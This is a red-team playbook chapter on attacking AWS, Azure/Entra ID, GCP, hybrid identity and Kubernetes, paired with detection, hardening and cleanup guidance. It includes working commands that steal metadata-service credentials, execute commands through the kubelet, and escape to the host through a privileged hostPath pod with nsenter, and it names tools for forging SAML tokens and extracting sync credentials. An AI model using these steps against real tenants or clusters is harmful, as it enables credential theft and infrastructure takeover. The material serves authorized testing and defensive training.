---
title: "Cloud, Hybrid Identity & Container Red Teaming"
description: "Authorized cloud and Kubernetes red-team playbook: AWS/Azure/Entra ID/GCP identity and privilege escalation, IMDS and token abuse, hybrid AD Connect/AD FS paths, Kubernetes RBAC and container escape, persistence, telemetry, hardening, labs, and official references."
chapter: 14
phase: "Cloud & Container"
difficulty: "advanced"
order: 14
tags: ["cloud", "azure", "entra-id", "aws", "gcp", "kubernetes", "containers", "hybrid-identity", "imds"]
---

## Operational Objective

Cloud red teaming tests whether **identity boundaries, control-plane permissions, workload identities, federation, network segmentation, and detection pipelines** prevent realistic paths from an initial credential or workload foothold to sensitive resources. Cloud scope is explicit by **tenant, subscription, project, account, region, cluster, and time window**; never assume a wildcard domain/DNS scope authorizes every cloud tenant or bucket with a similar name.

**Cloud safety rules:**

- Confirm which accounts/subscriptions/projects/tenants/clusters and regions are in scope; test only those.
- Avoid destructive actions (deleting data/buckets, disabling logging, creating real backdoor users/keys without cleanup plan). Prefer proof via read-only metadata or approved temporary roles with kill dates.
- Record all created credentials, roles, app secrets, policies, functions, pods, and infrastructure for cleanup; delete/rotate after proof.
- Do not access or exfiltrate real customer data; use approved test resources. Cloud providers' terms and client policies apply in addition to the RoE.

---

## 1. Cloud Identity & Control-Plane Fundamentals

| Provider | Identity Primitives | Auth / Token Model | Key Attack Surfaces |
|---|---|---|---|
| **AWS** | IAM users, groups, roles, policies, STS, IAM Identity Center, resource policies | Signature V4 (access key/secret), temporary STS credentials via role assumption/federation, instance metadata | Overprivileged roles/users, `iam:PassRole`, role trust policies, long-lived keys, public S3, IMDSv1, Lambda/EC2 privilege escalation |
| **Microsoft Azure / Entra ID** | Entra ID users, groups, apps/service principals, managed identities, Azure RBAC roles, PIM, Conditional Access | OAuth 2.0/OIDC tokens (Graph/ARM), PRT/refresh tokens, device join, SAML, app secrets/certs | Overprivileged RBAC, app consent/secrets, service principal ownership, managed identity abuse, AD Connect/AD FS, PRT/token theft |
| **Google Cloud** | Cloud Identity/Workspace, IAM members/roles, service accounts, organizations/folders/projects | OAuth 2.0 access tokens, service account keys, workload identity federation, metadata tokens | IAM policy bindings, service account keys/impersonation, org policy gaps, public buckets, metadata server |
| **Kubernetes** | ServiceAccounts, Users/Groups, RBAC Roles/Bindings, admission controllers | Bearer tokens, client certificates, OIDC, cloud workload identity | RBAC escalation, exposed kubelet/API, privileged pods, hostPath, secrets, admission webhooks, CI/CD credentials |
| **Hybrid identity** | AD DS + Entra ID via Entra Connect (formerly Azure AD Connect); AD FS; Seamless SSO | Password Hash Sync (PHS), Pass-through Auth (PTA), federation/SAML, PRT/device registration | AD Connect server/ADSync DB, MSOL/AD DS accounts, AD FS token signing keys, hybrid joined devices, password hash extraction |

### Identity Is the New Perimeter

Most cloud incidents do not begin with a network exploit; they begin with a **token, key, secret, misconfigured trust, or overprivileged identity**. Map every credential/path to effective permissions:

- **Long-lived secrets:** AWS access keys, Azure app client secrets/certs, GCP service account keys, Git/CI tokens, Kubernetes kubeconfigs.
- **Federation/trust:** AWS role trust policies (`sts:AssumeRole`, SAML/OIDC providers), Entra app permissions/consent, GCP workload identity pools, AD FS claims.
- **Workload identity:** EC2/EKS/ECS/Lambda roles, Azure managed identities, GCE/GKE service accounts, Kubernetes projected tokens.
- **Human/administrative paths:** PIM activation, break-glass accounts, support/helpdesk, AD Connect sync accounts, automation runbooks.

---

## 2. Unauthenticated Cloud Reconnaissance & Initial Access

### Tenant/Identity Discovery

```bash
# Microsoft identity metadata (public endpoints; authorized recon)
curl -s "https://login.microsoftonline.com/common/.well-known/openid-configuration" | head -c 2000
curl -s "https://login.microsoftonline.com/<tenant-domain>/.well-known/openid-configuration" | head -c 1000
curl -s "https://login.microsoftonline.com/getuserrealm.srf?login=user@<tenant-domain>&xml=1"
curl -s "https://autodiscover.<tenant-domain>/autodiscover/autodiscover.xml" | head -c 500
nslookup -type=TXT <tenant-domain>
nslookup -type=MX <tenant-domain>
```

These endpoints can reveal tenant ID, federation brand/type, cloud endpoints, and whether a domain is managed/federated. Use only approved domains and avoid interactive login attempts that could lock accounts.

### Cloud Storage, Subdomain & Secret Recon

```bash
# Subdomain and cloud asset discovery (approved domains)
subfinder -d example.com -silent | dnsx -silent
amass enum -passive -d example.com -o amass.txt
cloud_enum -k example -l cloud_enum.txt
# Inspect public storage names/buckets; do not access private data
curl -sI https://example-assets.s3.amazonaws.com/
curl -s https://storage.googleapis.com/example-assets/
aws s3 ls s3://example-assets/ --no-sign-request 2>&1 | head
```

- **GitHub/public repo secrets:** use `trufflehog github --org=<org>` (with approved token) or `gitleaks detect --source repo`; validate secrets only within scope and never use production secrets found in public data without authorization.
- **Job ads/press releases:** reveal providers, regions, SaaS, authentication methods, and architecture.
- **SaaS/third-party tenants:** vendor portals and MSP/partner access may bridge into client cloud tenants; check authorization before testing.

### Initial Access Paths

1. **Leaked/valid credentials** from phishing, password spray, public repo, or infostealer; validate with MFA/conditional access.
2. **SSRF to metadata service** from a cloud-hosted web app:
```bash
# AWS IMDSv1 (if enabled) — HTTP GET
curl -s http://169.254.169.254/latest/meta-data/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
# AWS IMDSv2 requires a session token
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
# Azure managed identity token
curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
# GCP metadata token
curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```
3. **Exposed CI/CD / Kubernetes / admin interfaces** (Jenkins, Argo CD, Grafana, Kubernetes API, kubelet, cloud consoles without proper access controls).
4. **OAuth consent / device code / token theft** from Chapter 13.
5. **Vulnerable public-facing workloads** in cloud (web app exploit → workload identity → control plane).

**Metadata defense:** enforce IMDSv2 (`HttpTokens: required`, hop limit 1) on AWS; restrict link-local access from application SSRF via egress filtering/proxy; use workload identity federation with short-lived tokens; avoid placing credentials in env vars/files/user data; block pod access to cloud metadata except through workload identity.

---

## 3. AWS Red-Team Workflow

### Enumeration

```bash
# Caller identity and configuration
aws sts get-caller-identity
aws configure list
aws eks list-clusters --region us-east-1

# IAM and permissions
aws iam list-users
aws iam list-roles
aws iam list-attached-user-policies --user-name <USER>
aws iam list-attached-role-policies --role-name <ROLE>
aws iam list-policies --scope Local
aws iam get-policy-version --policy-arn <POLICY_ARN> --version-id <VERSION>
aws iam list-role-policies --role-name <ROLE>

# Data, compute, secrets and logging
aws s3 ls
aws s3 ls s3://<BUCKET>/
aws s3api get-bucket-acl --bucket <BUCKET>
aws s3api get-bucket-policy --bucket <BUCKET>
aws ec2 describe-instances --region <REGION>
aws lambda list-functions --region <REGION>
aws secretsmanager list-secrets --region <REGION>
aws ssm describe-parameters --region <REGION>
aws cloudtrail describe-trails
aws cloudtrail get-trail-status --name <TRAIL>
aws organizations describe-organization 2>/dev/null
```

**Automated enumeration/post-exploitation (authorized only):** `Pacu` (attack framework with modules like `iam__enum_permissions`, `iam__privesc_scan`, `s3__enum`, `ec2__enum`, `secrets__enum`), `ScoutSuite` (`scout aws --profile <profile>`), `Prowler` (`prowler aws`), `CloudFox` (`cloudfox aws --profile <profile>`), `enumerate-iam`, `Steampipe`/`Powerpipe`. Validate findings manually; scanners generate false positives and read-only APIs may be logged.

### AWS Privilege Escalation Patterns

| Path | Permissions Needed | Exploitation Idea | Detection / Mitigation |
|---|---|---|---|
| **CreatePolicyVersion** | `iam:CreatePolicyVersion` on attached policy | Create new policy version with `*` and set as default | CloudTrail `CreatePolicyVersion`; restrict IAM policy mutations |
| **AttachUserPolicy / AttachRolePolicy** | `iam:AttachUserPolicy` / `AttachRolePolicy` | Attach AdministratorAccess to controlled user/role | `AttachUserPolicy`/`AttachRolePolicy`; least privilege, SCP boundaries |
| **PutUserPolicy / PutRolePolicy** | `iam:PutUserPolicy`/`PutRolePolicy` | Inline admin policy on self/role | `PutUserPolicy`/`PutRolePolicy`; deny IAM write except break-glass/admin roles |
| **PassRole + service** | `iam:PassRole` + `lambda:CreateFunction`/`UpdateFunctionCode`, `ec2:RunInstances`, `ecs:RegisterTaskDefinition`, `glue`/`sagemaker` | Pass privileged role to a service you control, execute code as that role | `PassRole` alert, condition `iam:PassedToService`, permission boundaries |
| **AssumeRole / UpdateAssumeRolePolicy** | `sts:AssumeRole` on role or `iam:UpdateAssumeRolePolicy` | Assume more privileged role or backdoor trust policy | `AssumeRole` CloudTrail; monitor trust policy changes, external account IDs, conditions |
| **SSM Run Command / EC2** | `ssm:SendCommand` or `ec2:RunInstances` with role | Execute on instance with instance profile, or launch with privileged role | SSM/CloudTrail events, guardrails preventing privileged instance profiles |
| **Lambda update** | `lambda:UpdateFunctionCode` on function with role | Execute code in Lambda using its execution role | CloudTrail `UpdateFunctionCode`; code signing, least privilege role |
| **Secrets/Parameter read** | `secretsmanager:GetSecretValue`, `ssm:GetParameter(s)` | Retrieve credentials/keys | `GetSecretValue` alerts; resource policies, KMS grants |
| **Data exfil** | `s3:GetObject`, `s3:ListBucket`, `rds:DescribeDBClusters`, snapshot access | Read sensitive buckets, snapshots, backups | S3 data events, GuardDuty, Macie, bucket policies |

```bash
# Assume a role (temporary creds) — lab/authorized
aws sts assume-role --role-arn arn:aws:iam::<ACCOUNT>:role/<ROLE> --role-session-name test-session
# Or with MFA
aws sts assume-role --role-arn ... --serial-number arn:aws:iam::<ACCOUNT>:mfa/<USER> --token-code <6_DIGITS>
# Save temporary credentials and verify
aws sts get-caller-identity
# PassRole to Lambda example (conceptual; authorization required)
aws lambda create-function --function-name test --runtime python3.12 --role arn:aws:iam::<ACCOUNT>:role/<ROLE> \
  --handler index.handler --zip-file fileb://function.zip --region <REGION>
```

**AWS persistence (cleanup required):** create additional access keys/users, attach policies, backdoor role trust policies, create cross-account roles, add Lambda layers/triggers, modify EC2 user data, install SSM associations, create CodePipeline/CodeBuild hooks. Defenders: CloudTrail in all regions + organization trail to immutable S3, GuardDuty, Security Hub, IAM Access Analyzer, credential report, `CreateAccessKey`/`CreateUser`/`UpdateAssumeRolePolicy` alerts, password/access-key rotation, SCPs, permission boundaries, `aws:PrincipalOrgID` trust conditions.

---

## 4. Microsoft Azure & Entra ID Red-Team Workflow

### CLI Enumeration

```bash
# Authenticate (authorized test account; prefer interactive/device flow with MFA)
az login
az account show
az account list --output table
az ad signed-in-user show
az ad user list --query "[].{UPN:userPrincipalName,ID:id}" -o table
az ad group list -o table
az ad group member list --group <GROUP_ID> -o table
az role assignment list --all -o table
az ad app list --all --query "[].{Name:displayName,AppId:appId}" -o table
az ad sp list --all --query "[].{Name:displayName,AppId:appId}" -o table
az keyvault list -o table
az storage account list -o table
az vm list -g <RESOURCE_GROUP> -o table
```

**Identity/tenant recon tools (authorized test tenant/engagement):**

- **ROADtools (`roadrecon`/`roadtx`):**
```bash
roadrecon auth -u '<USER>@<TENANT>' -p '<PASS>'
roadrecon gather
roadrecon gui
roadtx --help   # device/PRT/token utilities; check current ROADtools docs
```
- **AADInternals (PowerShell):**
```powershell
Import-Module AADInternals
Get-AADIntLoginInformation -Domain <tenant-domain>
Get-AADIntTenantID -Domain <tenant-domain>
Get-AADIntTenantDomains -Domain <tenant-domain>
# Other cmdlets for authenticated tenant enumeration/PRT/SAML require authorized context and tokens.
Get-Command -Module AADInternals | Select-Object Name
```
- **AzureHound / BloodHound CE:** collect Azure/Entra data to graph RBAC, app roles, service principals, managed identities, and attack paths. Use current AzureHound syntax per docs (e.g., `azurehound list -u <user> -p <pass> -o azure.json` or token-based auth); import into BloodHound CE.
- **MicroBurst / PowerShell** for Azure resource enumeration (`Get-AzDomainInfo`? check available functions with `Get-Command -Module MicroBurst`); **ScoutSuite** (`scout azure`), **Prowler** (`prowler azure`).

### Azure / Entra Privilege Paths

| Path | Requirement / Mechanism | Follow-Up | Detection / Hardening |
|---|---|---|---|
| **RBAC role assignment** | `Microsoft.Authorization/roleAssignments/write` (Owner/User Access Administrator) | Assign Contributor/Owner/Key Vault/Storage roles to controlled identity | Azure Activity `roleAssignments/write`; PIM, approval, deny assignments |
| **App registration / service principal** | `Application.ReadWrite.All` / ownership / `appRoleAssignment` rights | Add client secret/cert, grant Graph permissions, add owner, federated credential | Audit logs `Add service principal credentials`, `Add app role assignment`, `Update application`; restrict app ownership, consent policies |
| **Managed identity abuse** | Access to resource with system/user-assigned managed identity / `Managed Identity Contributor` | Request token from IMDS or assign identity to resource you control | Azure Activity `Microsoft.ManagedIdentity/*`, unusual token use; least privilege, workload identity federation |
| **Azure VM execution** | `Microsoft.Compute/virtualMachines/runCommand/action` or extensions/Contributor | Run command/script extension as SYSTEM/root on VM, steal workload identities/secrets | `runCommand/action`, extension install logs; restrict Contributor on VMs, Defender for Cloud, JIT |
| **Key Vault access** | Key Vault data-plane RBAC/access policy/secrets user | Read secrets/keys/certs, authenticate to other services | Key Vault audit logs, private endpoints, RBAC least privilege, purge protection |
| **Automation/Logic Apps/Functions** | Contributor/owner on automation account, logic/app service | Run runbooks/workflows with managed identity, exfiltrate/alter resources | Activity logs, runbook content monitoring, managed identity permissions |
| **AD Connect / hybrid** | Access to Entra Connect server/ADSync DB/service account | Extract MSOL/AD credentials, password hashes, manipulate sync/federation | Tier-0 protection, restrict server logons, monitor sync account, rotate credentials |
| **AD FS / federation** | Admin on AD FS or token-signing key theft | Golden SAML token forgery; persistent cloud access | Protect/rotate token-signing certs (HSM), audit AD FS config, monitor unusual SAML sign-ins |
| **PRT / device tokens** | Hybrid/Entra joined device compromise, token theft | Use PRT to obtain cloud tokens, bypass MFA for some apps | Device compliance/conditional access, token protection, Defender for Endpoint, revoke sessions |

```bash
# Example Azure execution via VM Run Command (requires in-scope permission)
az vm run-command invoke -g <RESOURCE_GROUP> -n <VM_NAME> \
  --command-id RunShellScript --scripts "id" --output json

# Example role assignment (high impact; use temporary/cleanup plan)
az role assignment create --assignee <OBJECT_ID> --role "Key Vault Secrets User" \
  --scope /subscriptions/<SUB_ID>/resourceGroups/<RG>/providers/Microsoft.KeyVault/vaults/<VAULT>

# Example app credential add (records secret; handle/delete securely)
az ad app credential reset --id <APP_ID> --append --display-name lab-test --years 1
```

**Entra ID / Microsoft 365 tools:** `ROADtools`, `AADInternals`, `AzureHound`, `TokenTactics`, `GraphRunner` (community, verify current), `Microsoft Graph PowerShell` (`Connect-MgGraph`), `Azure CLI`. **Defender for Cloud / Entra ID logs:** sign-in logs (interactive/non-interactive/service principal/managed identity), audit logs, Conditional Access insights, Identity Protection risk detections, Microsoft Defender XDR alerts. **High-signal alerts:** app credential added, new consent grant, role outside PIM, break-glass account usage, mass download, new federated credential, owner added to app/service principal, password reset by helpdesk followed by unusual sign-in, hybrid sync account activity.

**Azure persistence:** app secrets/certificates, federated credentials, extra owners, OAuth grants, RBAC assignments, managed identity assignments, runbooks/Logic Apps, VM extensions, automation schedules, custom domains/federation changes, additional authentication methods. Clean all up and revoke refresh tokens/sessions.

---

## 5. Google Cloud Red-Team Workflow

```bash
# Identity/context
gcloud auth list
gcloud config list
gcloud projects list
gcloud organizations list

# IAM, compute, storage and secrets
gcloud projects get-iam-policy <PROJECT_ID>
gcloud iam service-accounts list --project <PROJECT_ID>
gcloud iam service-accounts keys list --iam-account <SA_EMAIL>
gcloud compute instances list --project <PROJECT_ID>
gcloud storage buckets list --project <PROJECT_ID>
gcloud secrets list --project <PROJECT_ID>
gcloud functions list --project <PROJECT_ID>
gcloud run services list --project <PROJECT_ID>
# Metadata server token from a GCE/GKE workload
curl -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
```

**Privilege escalation concepts:** `resourcemanager.projects.setIamPolicy`, `iam.serviceAccounts.actAs` / `iam.serviceAccountTokenCreator` (impersonation), `iam.serviceAccountKeys.create`, `compute.instances.setMetadata`/`create` with SA, `cloudfunctions.functions.update`, `run.services.update`, `secretmanager.versions.access`, org policy gaps, default service account with broad project roles, and service account keys stored in repos/buckets. Enumerate with `ScoutSuite`/`Prowler`/`gcloud` and manual policy review; monitor Cloud Audit Logs for `SetIamPolicy`, `CreateServiceAccountKey`, impersonation, metadata changes. Persistence includes long-lived SA keys, new IAM bindings, service account token creators, Cloud Scheduler/Functions, and build triggers—remove/rotate after testing.

---

## 6. Kubernetes & Container Red Team

### Inside a Pod / Container

```bash
# Context and secrets
id; hostname; cat /proc/1/cgroup; ls -la /.dockerenv /run/.containerenv 2>/dev/null
env | sort
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
APISERVER=https://kubernetes.default.svc
curl -sk -H "Authorization: Bearer $TOKEN" "$APISERVER/api/v1/namespaces/$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)/pods" | head -c 2000

# RBAC and cluster objects (if kubectl/token available)
kubectl auth can-i --list
kubectl auth can-i create pods
kubectl auth can-i get secrets
kubectl auth can-i create clusterrolebinding
kubectl get pods,svc,ingress,secrets,serviceaccounts -A 2>/dev/null | head -100
kubectl get roles,rolebindings,clusterroles,clusterrolebindings -A -o wide | head -100
kubectl get nodes -o yaml | head -100
kubectl get validatingwebhookconfigurations,mutatingwebhookconfigurations
kubectl get daemonsets,cronjobs -A

# Container/host checks
mount | head -30
ls -la /var/run/docker.sock /run/docker.sock 2>/dev/null
docker ps 2>/dev/null
capsh --print 2>/dev/null
```

**Common Kubernetes escalation paths:**

| Path | Permission / Condition | Idea | Detection |
|---|---|---|---|
| **Secret read** | `get/list/watch secrets` | Read service-account tokens, DB creds, TLS keys | API audit `get secrets`; restrict by namespace/RBAC |
| **Pod creation** | `create pods` | Mount privileged/hostPath/hostPID, steal node SA token/access host | Audit pod create with privileged/hostPath; Pod Security Admission, OPA/Kyverno |
| **RBAC escalation** | `bind`, `escalate`, `impersonate`, create/update rolebindings/roles, `patch clusterroles` | Bind to cluster-admin or edit role rules | Audit RBAC writes; restrict `bind`/`escalate`; CI/CD controls |
| **Service account token** | `create serviceaccounts/token` or `impersonate serviceaccounts` | Obtain tokens for privileged SAs | Audit tokenrequests; least privilege |
| **CRD/custom controllers** | Write CRDs/operator resources | Persist/execute via controller | Audit CRD changes; admission policies |
| **Node/kubelet** | Network access to kubelet 10250 with auth/anonymous enabled | Exec/run commands on pods, read logs | Kubelet authn/authz, network policy; audit/log kubelet |
| **Admission webhooks** | Create/update validating/mutating webhook configs | Intercept/modify every admission; persistence | Audit webhook writes; restrict webhook permissions |

```bash
# Check kubelet API (lab/authorized)
curl -sk https://<NODE_IP>:10250/pods | head -c 1000
curl -sk -X POST "https://<NODE_IP>:10250/run/<NAMESPACE>/<POD>/<CONTAINER>" -d "cmd=id"

# Privileged debug pod example (requires create pods) — host filesystem + PID namespace
cat <<'EOF' | kubectl apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: debug-host
spec:
  hostPID: true
  hostNetwork: true
  containers:
    - name: shell
      image: alpine:3.20
      securityContext:
        privileged: true
      command: ["/bin/sh", "-c", "sleep 3600"]
      volumeMounts:
        - name: host
          mountPath: /host
  volumes:
    - name: host
      hostPath:
        path: /
EOF
# Inside the container (once running): nsenter --target 1 --mount --uts --ipc --net --pid -- sh
kubectl delete pod debug-host
```

**Docker/container escape primitives:** privileged container + device/host mounts, hostPath `/`, `hostPID` + `nsenter`, mounted `/var/run/docker.sock` (create privileged container with `-v /:/host`), `CAP_SYS_ADMIN` mounts/cgroups, exposed kubelet, vulnerable container runtime/kernel. **Tools:** `deepce`, `peirates`, `kube-hunter` (external/cluster), `kube-bench` (CIS benchmark), `kubectl-who-can`/`rbac-police`, `kubesploit`/`cdk` (container tools). Validate context and authorization; cluster tools can be disruptive.

**Defenses:** Pod Security Standards (Restricted), admission policies (Kyverno/Gatekeeper/OPA), non-root/read-only root filesystem/drop capabilities/seccomp, network policies, cloud workload identity instead of static keys, external secrets, minimal RBAC (no wildcard verbs/resources), protect kubelet and etcd, disable anonymous auth, audit logs shipped off-cluster, image signing/scanning, admission webhook integrity monitoring, and no Docker socket mounts.

---

## 7. Hybrid Identity & Federation Deep Dive

### Entra Connect / AD Connect

Entra Connect syncs AD objects to Entra ID using an on-premises **ADSync** server and service accounts (e.g., `MSOL_*`, `AZUREADSSOACC$` for Seamless SSO). Compromise of the AD Connect server can expose directory credentials/hybrid control.

- **Password Hash Sync (PHS):** password hashes synchronized to Entra ID; on-prem AD compromise can yield domain creds (DCSync) and hybrid sync account access.
- **Pass-through Authentication (PTA):** authentication agents validate on-prem; compromise of agents can allow auth manipulation.
- **Federation (AD FS):** token-signing certificate/key compromise enables forged SAML tokens (Golden SAML) valid for cloud apps; AD FS farm admin = high impact.
- **Seamless SSO:** computer account `AZUREADSSOACC$` key; theft allows forging Kerberos tickets used for SSO.
- **PRT/device tokens:** hybrid/Entra joined devices issue Primary Refresh Tokens used by Windows SSO; device theft/token extraction can bypass some MFA. Protect devices, enable token protection/device compliance, monitor anomalous token use.

**Testing paths (authorized):**

1. On-prem AD compromise → find AD Connect server/ADSync DB/accounts → extract sync credentials/config (`Get-AADIntSyncCredentials` on AD Connect server in AADInternals lab; or inspect ADSync SQL DB / config files) → verify Entra permissions. The `MSOL_*` account often has directory replication rights on-prem (check with BloodHound); treat as Tier-0.
2. AD FS admin/cert theft → export token-signing cert (`ADFSDump`/certutil) → forge SAML token (`AADInternals` `New-AADIntSAMLToken` lab usage) → access approved cloud proof.
3. Device join/PRT → use `roadtx`/`AADInternals` in lab tenant to acquire tokens/PRT; test Conditional Access/device compliance/token protection. Never extract PRTs from real user devices outside scope.
4. Entra app/SP compromise → add secret/federated credential/owner or consent grant → use Graph tokens to enumerate/access approved resources; audit and revoke.

**Detection/hardening:** treat AD Connect/AD FS as Tier-0, restrict admin logon, monitor ADSync DB access/config changes, rotate MSOL/AD FS keys after compromise, enforce strong certificate mapping/protect AD CS, cloud-only break-glass accounts, Conditional Access + PIM + phishing-resistant MFA + device compliance, monitor `Seamless SSO` computer account activity, enable Entra ID audit/sign-in logs to SIEM, Defender for Identity/Cloud Apps/XDR, token protection, workload identity federation instead of secrets.

---

## 8. Cloud Persistence, Detection & Cleanup

| Provider | Common Persistence | Telemetry | Cleanup |
|---|---|---|---|
| **AWS** | IAM access keys/users/roles, trust policy changes, Lambda triggers/layers, EC2 user data/SSH keys, SSM associations, Secrets Manager entries, CodePipeline hooks | CloudTrail management/data events, GuardDuty, IAM credential report, Config, VPC Flow/DNS | Delete keys/users/roles/policies, restore trust/bucket policies, remove Lambda/SSM/EC2 artifacts, rotate credentials |
| **Azure/Entra** | App secrets/certs, federated credentials, app owners/consent, RBAC assignments, managed identities, automation/Logic Apps, VM extensions/run commands, federation/AD FS changes | Entra ID audit/sign-in logs, Azure Activity, Defender for Cloud/XDR, Key Vault logs, AD FS/AD Connect logs | Remove credentials/owners/consents/assignments, delete automation/extensions, revoke sessions/refresh tokens, rotate keys |
| **GCP** | SA keys, IAM bindings, service account impersonation, Cloud Functions/Run/Scheduler, metadata changes, build triggers | Cloud Audit Logs (Admin/Data), Security Command Center, GCP IAM logs | Delete keys/bindings/functions/jobs, restore policies, rotate SAs |
| **Kubernetes** | Admission webhooks, DaemonSet/CronJob, SA tokens, clusterrolebinding, malicious image, kubeconfig | Kubernetes API audit logs, runtime/EDR, admission logs, image scanners | Delete objects/webhooks, remove bindings, rotate tokens, rebuild compromised pods/images |

**Cloud detection engineering:** centralize logs into SIEM/data lake with immutable retention; alert on credential creation, IAM/policy changes, role/owner grants, federation/trust changes, app credential adds, MFA changes, suspicious sign-ins (impossible travel, non-interactive token anomalies), mass data access, logging disabled, security group/firewall changes, and unusual workload token requests. Use cloud-native CNAPP/CSPM (Defender for Cloud, GuardDuty/Security Hub, Security Command Center, Wiz/Orca if present) and validate detections with purple-team tests.

---

## 9. Cloud & Container Lab Exercises

1. In an isolated AWS account, create an IAM user with limited permissions; enumerate with `aws` CLI and Pacu; identify a safe privilege-escalation path in a lab policy; clean up.
2. In a Microsoft 365 test tenant, restrict consent and test app secret/consent/PRT paths with `ROADtools`/`AADInternals`; audit logs, revoke tokens, delete app.
3. In a GCP test project, test service account impersonation and metadata token retrieval from a GCE VM; write detection queries for `SetIamPolicy`/SA key creation.
4. In a kind/minikube cluster, deploy a pod with a mounted service account token; enumerate RBAC; demonstrate a `get secrets` or `create pods` privilege escalation path; apply NetworkPolicy/Pod Security and re-test.
5. In a lab Kubernetes cluster, test kubelet authorization and etcd exposure; document fixes (authn/authz, firewall, TLS).
6. Build a hybrid lab (AD + Entra Connect/AD FS if license/lab allows): map AD Connect/MSOL/AD FS trust path, record logs, and write an incident runbook for token-signing key compromise and session revocation.

---

## References

- AWS — [IAM User Guide](https://docs.aws.amazon.com/IAM/latest/UserGuide/), [Instance Metadata Service (IMDSv2)](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html), [CloudTrail](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/cloudtrail-user-guide.html), [GuardDuty](https://docs.aws.amazon.com/guardduty/latest/ug/what-is-guardduty.html)
- AWS — [IAM security best practices](https://docs.aws.amazon.com/IAM/latest/UserGuide/best-practices.html) & [S3 Block Public Access](https://docs.aws.amazon.com/AmazonS3/latest/userguide/access-control-block-public-access.html)
- Microsoft Learn — [Microsoft Entra ID documentation](https://learn.microsoft.com/en-us/entra/identity/), [Conditional Access](https://learn.microsoft.com/en-us/entra/identity/conditional-access/overview), [App consent](https://learn.microsoft.com/en-us/entra/identity/enterprise-apps/configure-user-consent)
- Microsoft Learn — [Microsoft Entra Connect overview](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/whatis-azure-ad-connect) and [AD FS design/security](https://learn.microsoft.com/en-us/windows-server/identity/ad-fs/ad-fs-overview)
- Microsoft Learn — [Microsoft Defender for Cloud](https://learn.microsoft.com/en-us/azure/defender-for-cloud/defender-for-cloud-introduction) and [Microsoft Graph security/audit](https://learn.microsoft.com/en-us/graph/security-integration)
- Google Cloud — [IAM documentation](https://cloud.google.com/iam/docs/overview), [Metadata server](https://cloud.google.com/compute/docs/metadata/overview), [Cloud Audit Logs](https://cloud.google.com/logging/docs/audit)
- Kubernetes — [RBAC Authorization](https://kubernetes.io/docs/reference/access-authn-authz/rbac/), [Pod Security Standards](https://kubernetes.io/docs/concepts/security/pod-security-standards/), [Audit Logging](https://kubernetes.io/docs/tasks/debug/debug-cluster/audit/)
- ROADtools — [ROADtools documentation](https://github.com/dirkjanm/ROADtools)
- AADInternals — [AADInternals documentation/wiki](https://github.com/Gerenios/AADInternals) and [aadinternals.com](https://aadinternals.com/)
- AzureHound — [BloodHound AzureHound](https://github.com/BloodHoundAD/AzureHound) / [BloodHound CE docs](https://bloodhound.specterops.io/)
- Pacu — [RhinoSecurityLabs/pacu](https://github.com/RhinoSecurityLabs/pacu)
- ScoutSuite — [nccgroup/ScoutSuite](https://github.com/nccgroup/ScoutSuite)
- Prowler — [prowler-cloud/prowler](https://github.com/prowler-cloud/prowler)
- CloudFox — [BishopFox/cloudfox](https://github.com/BishopFox/cloudfox)
- `peirates` — [inguardians/peirates](https://github.com/inguardians/peirates), `deepce` — [stealthcopter/deepce](https://github.com/stealthcopter/deepce)
- `kube-bench` — [aquasecurity/kube-bench](https://github.com/aquasecurity/kube-bench), `kube-hunter` — [aquasecurity/kube-hunter](https://github.com/aquasecurity/kube-hunter)
